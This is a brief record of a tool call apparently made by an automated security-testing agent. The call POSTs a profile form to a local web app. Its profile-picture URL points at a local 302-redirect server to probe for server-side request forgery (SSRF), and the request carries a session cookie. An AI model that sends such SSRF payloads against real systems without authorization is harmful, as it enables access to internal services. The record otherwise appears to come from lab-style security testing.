# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"SSRF 指向带图片 Content-Type 的 302 跳转服务器","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"email":"t1@example.com","first_name":"T","last_name":"U","profile_picture_url":"http://127.0.0.1:5555/jump3"},"headers":{"Cookie":"session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2N7Q.1Ex46T8o1uWTOKABrqK3lSZEDkg"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32822/profile"},"identifier":"ssrf_302_png_redirect"}
```

